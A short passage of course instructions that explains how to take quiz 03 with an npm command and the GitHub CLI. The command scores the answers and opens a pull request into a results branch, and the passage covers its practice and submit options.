Run it in your copy with `gh` logged in, on whatever branch you are on (uncommitted changes are fine). You do **not** create a branch or switch to one: at the end the command shows your score with explanations and asks "Open a PR with these answers? (Y/n)" (Enter = yes). Then it creates its own branch `quiz/03-<time>` from `origin/results` in a temporary folder, writes `progress/quiz/03.json`, pushes it and opens the PR `[03.quiz] Quiz` into `results`, and prints the PR link. Your folder and branches stay as they are. Merge the PR once course-check is green. Retake it as often as you like; the best attempt counts. `npm run quiz -- 03 --practice` tries it without submitting, and `npm run quiz -- 03 --submit` sends your last saved answers: after you answered **n** to "Open a PR with these answers?" (nothing is sent or scored until then), or if the push or the PR failed. Taking the quiz again replaces the saved answers. Details: [Points and levels](../../README.md#points-and-levels).
